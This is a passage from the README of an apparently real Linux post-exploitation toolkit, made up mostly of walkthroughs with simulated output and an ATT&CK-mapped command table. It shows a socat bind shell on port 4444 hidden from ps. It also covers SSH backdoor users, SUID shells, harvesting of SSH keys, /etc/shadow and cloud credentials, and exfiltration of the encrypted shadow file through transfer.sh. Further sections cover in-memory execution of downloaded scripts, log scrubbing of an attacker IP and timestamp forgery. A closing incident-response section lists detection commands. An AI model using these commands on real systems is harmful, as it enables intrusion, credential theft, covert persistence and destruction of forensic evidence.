[+] socat: 2.1MB downloaded to /tmp/socat
[+] nc: 1.5MB downloaded to /tmp/nc
[+] pspy: 3.2MB downloaded to /tmp/pspy

# 3. Create hidden working environment
CACM> xhome /dev/shm/.workspace
[+] Created hidden workspace: /dev/shm/.workspace
[+] Set permissions: 700
[+] Environment configured

# 4. Establish stealth backdoor
CACM> xtmux new -s persistence
[*] Created hidden tmux session: persistence
[+] Session will not appear in 'tmux list-sessions'

# Run backdoor in hidden session
CACM> xtmux send -s persistence "/tmp/socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash"

# 5. Hide critical processes
CACM> hide list
[*] Found processes to hide:
  PID: 15234 - socat TCP-LISTEN:4444
CACM> hide 15234
[+] Process 15234 hidden from ps, top, htop

# 6. Monitor administrator activity
CACM> tit list
[*] Found admin sessions:
  PID: 9999 - /bin/bash (user: root)
  PID: 8888 - /bin/bash (user: admin)
CACM> tit read 9999
[*] Monitoring root session...
[2024-01-15 14:30:00] systemctl status ssh
[2024-01-15 14:30:15] tail -f /var/log/auth.log
[2024-01-15 14:30:30] mysql -u root -p
```

#### ssh_backdoor - SSH Backdoor User Management
**Function**: Create and manage SSH backdoor users for persistence

**ATT&CK**: T1136.001 (Create Account: Local Account)

**Usage**:
```bash
# Create SSH backdoor user
ssh_backdoor add backup_user

# List all backdoor users
ssh_backdoor list

# Remove backdoor user
ssh_backdoor remove backup_user

# Hide user (from who, w commands)
ssh_backdoor hide backup_user

# Test SSH connection
ssh_backdoor test backup_user

# Configure SSH service
ssh_backdoor config
```

#### suidshell - SUID Shell Backdoor
**Function**: Create SUID shell backdoor for privilege escalation

**ATT&CK**: T1548.001 (Abuse Elevation Control Mechanism: Setuid and Setgid)

**Usage**:
```bash
# Create SUID shell backdoor
suidshell create /tmp/.shell

# Delete SUID shell backdoor
suidshell delete /tmp/.shell

# List existing SUID shells
suidshell list
```

#### portmux - Port Multiplexing
**Function**: Implement port multiplexing for covert channels on existing service ports

**ATT&CK**: T1090.001 (Internal Proxy)

**Usage**:
```bash
# Setup port multiplexing (multiplex port 22 as 4444)
portmux setup 22 4444 secret_trigger

# Activate port multiplexing
portmux activate target.com:22 secret_trigger

# Deactivate port multiplexing
portmux deactivate target.com:22 secret_trigger

# Test port multiplexing
portmux test target.com 22 secret_trigger
```

#### historydel - Command History Cleanup
**Function**: Delete shell command history records to remove operation traces

**ATT&CK**: T1070.003 (Indicator Removal: Clear Command History)

**Usage**:
```bash
# Delete specific line range from history
historydel 100-200

# Delete history containing specific keywords
historydel keyword "password"

# Clear entire history file
historydel clear

# Delete last N commands
historydel last 50
```

#### sshmon - SSH Monitoring and Data Transmission
**Function**: Monitor SSH connections and data transmission, record SSH session content

**ATT&CK**: T1040 (Network Sniffing)

**Usage**:
```bash
# Start SSH monitoring
sshmon start

# Start monitoring with custom output file
sshmon start --output /tmp/.ssh_logs

# Start encrypted monitoring
sshmon start --encrypt secret_key

# Start stealth mode monitoring
sshmon start --stealth --silent

# Check monitoring status
sshmon status

# View monitoring logs
sshmon logs

# View recent logs
sshmon logs --tail

# View raw logs
sshmon logs --raw

# Decrypt and view logs
sshmon logs --decrypt secret_key

# Stop monitoring
sshmon stop

# Clean all monitoring data
sshmon clean
```

### Case 3: Data Collection and Stealth Exfiltration

```bash
# 1. Comprehensive credential collection
CACM> loot
[*] Collecting credentials and secrets...
[🔑] SSH Keys:
[+] /home/alice/.ssh/id_rsa (2048-bit RSA)
[+] /root/.ssh/id_rsa (4096-bit RSA)
[🔐] Password Files:
[+] /etc/shadow (readable via sudo)
[+] /var/backups/passwd.bak
[🎫] API Keys & Tokens:
[+] /home/alice/.aws/credentials
[+] /opt/webapp/.env (DB_PASSWORD=secret123)

# 2. Advanced secret scanning
CACM> np /etc/ /home/ /opt/ | less -R
[🔍] Advanced scanning with Chinese support...
[+] /etc/mysql/my.cnf: password = mysql_secret_2024
[+] /home/bob/.bashrc: export API_KEY=sk-1234567890abcdef
[+] /opt/app/config.ini: 数据库密码 = chinese_secret_123

# 3. Search for specific files
CACM> find_subdomains company.com /var/log /etc
[+] Found in /etc/nginx/sites-available/default:
    api.company.com
    admin.company.com
    internal.company.com

# 4. Search for sensitive information
CACM> hgrep password /var/log/ /etc/ /home/
[📁] /var/log/mysql/error.log
   Line 245: Access denied for user 'backup'@'localhost' (using password: YES)
[📁] /etc/apache2/.htpasswd
   Line 1: admin:$apr1$xyz$encrypted_password_hash

# 5. Encrypt sensitive data
CACM> enc /home/alice/.ssh/id_rsa
[*] Encrypting with AES-256-GCM...
[+] Encrypted: /home/alice/.ssh/id_rsa.enc
CACM> enc /etc/shadow
[*] Encrypting system file...
[+] Encrypted: /tmp/.shadow.enc

# 6. Stealth data exfiltration
CACM> transfer /tmp/.shadow.enc --service transfer.sh --encrypt
[*] Double-encrypting for transfer...
[*] Uploading via transfer.sh...
[+] Upload successful!
[*] URL: https://transfer.sh/abc123/encrypted_data
[*] Auto-expires in: 14 days

# 7. Clean up traces
CACM> shred -u /home/alice/.ssh/id_rsa
[+] Original key securely deleted
CACM> xlog /var/log/auth.log "192.168.1.100"
[*] Removed 23 lines containing attacker IP
CACM> xlog --systemd --service ssh
[*] Cleared SSH service logs (2.1MB removed)

# 8. Timestamp manipulation
CACM> notime_cp /etc/passwd /tmp/.backup_passwd
[*] Copied with full timestamp preservation
CACM> ctime /tmp/.shadow.enc
[*] Set ctime to match mtime (appears older)
```

### Case 4: Network Proxy and Stealth Communication

```bash
# 1. Establish TCP proxy
CACM> xbounce :8080 internal.company.com:3306
[*] TCP proxy: 0.0.0.0:8080 -> internal.company.com:3306
[+] Proxy established for database access

# 2. Use ghost IP for scanning
CACM> xghostip 10.255.255.255 192.168.1.0/24 -scan
[*] Using non-existing source IP: 10.255.255.255
[*] Stealth scanning target network...
[+] Responses captured via raw sockets

# 3. Stealth SSH connection
CACM> xssh admin@192.168.1.20 --stealth
[*] Establishing stealth SSH connection...
[*] Disabling host key checking...
[*] Suppressing connection logs...
[+] Connected without leaving traces

# 4. Stealth file transfer
CACM> xscp --stealth /tmp/tools.tar.gz admin@192.168.1.20:/tmp/.cache/
[*] Stealth SCP transfer initiated...
[*] Transfer completed: 15.2MB in 3.2s
[*] No logs generated on target system

# 5. Memory execution of tools
CACM> dl https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | memexec
[*] Downloading linpeas.sh...
[*] Executing directly in memory...
[*] No disk artifacts created
[+] Memory execution completed
```

### Case 5: Advanced Anti-Forensics Techniques

```bash
# 1. Timestamp manipulation
CACM> notime /etc/passwd "touch /tmp/backdoor.sh"
[*] Executing at /etc/passwd timestamp...
[*] System time: 2024-01-10 08:30:15
[+] Backdoor created with legitimate timestamp

# 2. Comprehensive log cleaning
CACM> xlog /var/log/auth.log "Failed password.*192\.168\.1\.100"
[*] Removing failed login attempts...
[+] Cleaned 15 authentication failures

CACM> xlog /var/log/apache2/access.log "192\.168\.1\.100"
[*] Removing web access logs...
[+] Cleaned 234 access log entries

CACM> xlog --systemd --since "2024-01-15 10:00:00"
[*] Clearing recent systemd logs...
[+] Removed 5.2MB of recent system logs

# 3. Secure file deletion
CACM> shred -n 7 -u /tmp/sensitive_data.txt
[*] 7-pass secure deletion...
[+] File completely unrecoverable

# 4. Process hiding verification
CACM> hide status
[*] Hidden processes:
  PID: 15234 - socat (hidden from: ps, top, htop, pgrep)
  PID: 16789 - nc (hidden from: ps, top, htop, pgrep)
[+] 2 processes successfully hidden
```

## 📋 Complete Command Reference

### Information Gathering
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `sub` | Subdomain discovery | T1590.005 | `sub example.com` |
| `ws` | System information collection | T1082 | `ws -v -o info.txt` |
| `scan` | Port scanning | T1046 | `scan 192.168.1.0/24 -p 22,80,443` |
| `dns` | DNS queries | T1590.005 | `dns example.com MX` |
| `rdns` | Reverse DNS queries | T1590.005 | `rdns 192.168.1.0/24` |
| `xpty` | Terminal user discovery | T1033 | `xpty -v` |
| `edr` | Security product detection | T1518.001 | `edr --type av` |

### File Operations
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `wfind` | Writable directory discovery | T1083 | `wfind /tmp /var` |
| `hgrep` | Advanced text search | T1083 | `hgrep password /etc/` |
| `find_subdomains` | Subdomain file search | T1083 | `find_subdomains company.com` |
| `enc` | File encryption | T1027 | `enc secret.txt` |
| `dec` | File decryption | T1027 | `dec secret.txt.enc` |
| `shred` | Secure deletion | T1070.004 | `shred -u sensitive.txt` |
| `np` | Advanced secret scanner | T1552.001 | `np /etc/ \| less -R` |
| `loot` | Credential collection | T1552.001 | `loot --passwords` |

### Network Tools
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `dl` | Multi-protocol download | T1071.001 | `dl https://example.com/file.txt` |
| `xbounce` | TCP traffic forwarding | T1090.001 | `xbounce :8080 target.com:80` |
| `xghostip` | Ghost IP operations | T1090.003 | `xghostip 10.0.0.1 target.com` |
| `xssh` | Stealth SSH connection | T1021.004 | `xssh user@host --stealth` |
| `xscp` | Stealth file transfer | T1021.004 | `xscp --stealth file.txt user@host:/tmp/` |
| `transfer` | File upload service | T1041 | `transfer file.txt --service transfer.sh` |

### Process Management
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `hide` | Process hiding | T1055 | `hide 1234` |
| `tit` | User input monitoring | T1056.001 | `tit read 1234` |
| `memexec` | Memory execution | T1055 | `memexec /usr/bin/id` |
| `xsu` | User switching | T1134.001 | `xsu root "id"` |

### System Persistence
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `xhome` | Hidden working directory | T1564.001 | `xhome /tmp/.workspace` |
| `xtmux` | Hidden tmux sessions | T1564.001 | `xtmux new -s hidden` |
| `bin` | Tool download | T1105 | `bin nmap curl jq` |
| `lpe` | Privilege escalation detection | T1068 | `lpe --fast` |
| `ssh_backdoor` | SSH backdoor user | T1136.001 | `ssh_backdoor create backup_user` |
| `suidshell` | SUID shell backdoor | T1548.001 | `suidshell create /tmp/.shell` |
| `portmux` | Port multiplexing | T1090.001 | `portmux setup 22 4444` |
| `sshmon` | SSH monitoring | T1040 | `sshmon start` |

### Timestamp Operations
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `notime` | Timestamp disguised execution | T1070.006 | `notime /etc/passwd "touch file"` |
| `ctime` | Modify creation time | T1070.006 | `ctime /tmp/file` |
| `notime_cp` | Timestamp preserving copy | T1070.006 | `notime_cp source.txt dest.txt` |

### Log Cleaning
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `xlog` | Log cleaning | T1070.003 | `xlog /var/log/auth.log "pattern"` |
| `historydel` | Command history cleanup | T1070.003 | `historydel 100-200` |

### Utility Tools
| Command | Function | ATT&CK | Example |
|---------|----------|--------|---------|
| `common` | Common command collection | T1083 | `common lt /var/log` |

## 🔧 Environment Configuration

### HS_TOKEN - Encryption Key
```bash
# Set encryption key
export HS_TOKEN="your_secret_key_here"

# Use environment variable for encryption
echo "sensitive data" | enc

# Use environment variable for decryption
cat encrypted_file.enc | dec
```

### CACM_HOME - Working Directory
```bash
# Set CACM working directory
export CACM_HOME="/tmp/.cacm_workspace"

# Tool will automatically use this directory for temporary files
```

## ⚠️ Important Considerations

### 1. Legal Usage
- **Authorized Testing Only**: This tool is for authorized penetration testing and security research only
- **Comply with Laws**: Strictly comply with local laws and regulations, do not use for illegal activities
- **Obtain Clear Authorization**: Must obtain clear written authorization from target system owners before use
- **Document Testing Activities**: Recommend detailed documentation of all testing activities for analysis and reporting

### 2. Permission Requirements
- **Root Permission Functions**: The following functions require root permissions
  - `notime` - Timestamp disguised execution
  - `ctime` - Modify file creation time
  - `notime_cp` - Complete timestamp copying
  - `hide` - Process hiding (some functions)
  - `xlog --systemd` - systemd log cleaning
- **Regular User Functions**: Most functions can run under regular user permissions
- **Privilege Escalation**: Use `lpe` command to detect privilege escalation opportunities

### 3. Environment Compatibility
- **Primary Support**: Linux systems (Ubuntu, CentOS, Debian, RHEL, etc.)
- **Partial Support**: macOS (some functions may be limited)
- **Not Supported**: Windows systems (recommend using WSL)
- **Architecture Support**: x86_64, ARM64

### 4. Detection Evasion
- **Stealth Mode**: Most commands provide stealth options (such as `--stealth`)
- **Process Hiding**: `hide` command can hide critical processes
- **Log Cleaning**: `xlog` command can clean operation traces
- **Timestamp Manipulation**: Timestamp operation commands can disguise file creation time
- **⚠️ Note**: Cannot guarantee 100% stealth, advanced EDR may still detect

### 5. Data Security
- **Encryption Strength**: Uses AES-256-GCM encryption algorithm
- **Key Management**: Properly manage `HS_TOKEN` environment variable
- **Key Loss**: Lost keys will make encrypted data unrecoverable
- **Secure Deletion**: Use `shred` command to securely delete sensitive files

### 6. Network Security
- **Proxy Usage**: Recommend using proxy or VPN for network functions
- **Traffic Encryption**: Use encrypted protocols for network transmission when possible
- **IP Spoofing**: Can use `xghostip` for IP address spoofing
- **Connection Stealth**: SSH/SCP commands provide stealth connection options

### 7. Performance Impact
- **Resource Consumption**: Some functions (like large-scale scanning) may consume significant system resources
- **Network Bandwidth**: File transfer and download functions will occupy network bandwidth
- **Disk Space**: Tool downloads and logging require sufficient disk space
- **Recommendation**: Verify performance impact in test environment first

### 8. Troubleshooting
- **Permission Errors**: Check if you have sufficient permissions to execute specific functions
- **Network Issues**: Confirm network connection and firewall settings
- **Missing Dependencies**: Some functions may require system dependency packages
- **Version Compatibility**: Ensure system version is compatible with the tool

## 🚨 Incident Response Guide

### Detecting CACM Tool Usage
If you are a system administrator or security analyst, here are indicators for detecting CACM tool usage:

#### 1. File System Indicators
```bash
# Look for suspicious hidden directories
find /tmp /dev/shm -name ".*" -type d 2>/dev/null

# Look for suspicious binary files
find /tmp /dev/shm -name "*cacm*" -o -name "*CACM*" 2>/dev/null

# Check recently modified executable files
find /tmp /dev/shm -type f -executable -mtime -1 2>/dev/null
```

#### 2. Process Monitoring
```bash
# Check suspicious processes
ps aux | grep -E "(socat|nc|ncat)" | grep -v grep

# Check hidden tmux sessions
ls -la /tmp/tmux-* 2>/dev/null

# Monitor system calls
strace -p <suspicious_pid> 2>&1 | grep -E "(ptrace|process_vm_readv)"
```

#### 3. Network Monitoring
```bash
# Check suspicious network connections
netstat -tulpn | grep -E ":(4444|8080|1080)"

# Monitor DNS queries
tcpdump -i any port 53 | grep -E "(crt\.sh|ip\.thc\.org)"

# Check proxy connections
lsof -i | grep -E "(LISTEN|ESTABLISHED)" | grep -v ":22\|:80\|:443"
```

#### 4. Log Analysis
```bash
# Check authentication log anomalies
grep -E "(Failed password|Invalid user)" /var/log/auth.log | tail -20

# Check system log time anomalies
journalctl --since "1 hour ago" | grep -E "(time|clock)"

# Check file access logs
ausearch -f /etc/passwd -f /etc/shadow 2>/dev/null
```

### Cleanup and Recovery
```bash
# Terminate suspicious processes
pkill -f "socat\|nc\|ncat"

# Clean temporary files
rm -rf /tmp/.*cacm* /dev/shm/.*workspace* 2>/dev/null

# Restore system time (if modified)
ntpdate -s time.nist.gov

# Reset file permissions
chmod 644 /etc/passwd /etc/group
chmod 600 /etc/shadow
```

## 📚 References

### Official Resources
- [Project GitHub Repository](https://github.com/RuoJi6/CACM)
- [CACM Tool Documentation](https://github.com/RuoJi6/CACM/wiki)
- [Release Page](https://github.com/RuoJi6/CACM/releases)

### Security Frameworks
- [MITRE ATT&CK Framework](https://attack.mitre.org/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

### Technical Documentation
- [Go Language Official Documentation](https://golang.org/doc/)
- [Linux System Call Manual](https://man7.org/linux/man-pages/)
- [Penetration Testing Execution Standard (PTES)](http://www.pentest-standard.org/)

### Related Tools
- [fscan - Internal Network Comprehensive Scanner](https://github.com/shadow1ng/fscan)
- [linPEAS - Linux Privilege Escalation Detection](https://github.com/carlospolop/PEASS-ng)
- [hackshell - Penetration Testing Toolkit](https://github.com/hackerschoice/hackshell)

### Learning Resources
- [Penetration Testing Learning Path](https://github.com/enaqx/awesome-pentest)
- [Red Team Technical Resources](https://github.com/yeyintminthuhtut/Awesome-Red-Teaming)
- [Linux Security Hardening Guide](https://github.com/trimstray/linux-hardening-checklist)

## 🤝 Contributing

### Reporting Issues
1. Create an Issue on GitHub
2. Describe the problem and reproduction steps in detail
3. Provide system environment information
4. Attach relevant logs or screenshots

### Feature Suggestions
1. Check if similar suggestions already exist
2. Describe feature requirements in detail
3. Explain use cases and value
4. Consider security and compliance implications

### Code Contributions
1. Fork the project repository
2. Create a feature branch
3. Write code and tests
4. Submit a Pull Request
5. Wait for code review

## 📄 License

This project is licensed under the MIT License. See the [LICENSE](https://github.com/RuoJi6/CACM/blob/main/LICENSE) file for details.

## 🔒 Disclaimer

**Important Notice**:

1. **Legal Use**: This tool is for security research and authorized penetration testing only
2. **User Responsibility**: Users are fully responsible for their actions and legal consequences
3. **Developer Disclaimer**: Developers assume no legal responsibility for misuse or abuse of this tool
4. **Authorization Required**: Must obtain clear written authorization from target system owners before use
5. **Educational Purpose**: This tool is primarily for security education and defense capability improvement

**By using this tool, you acknowledge that you have read, understood, and agree to comply with the above terms.**

---

*Last updated on: July 28, 2025*
*Version: v1.0*
*Author: RuoJi6*
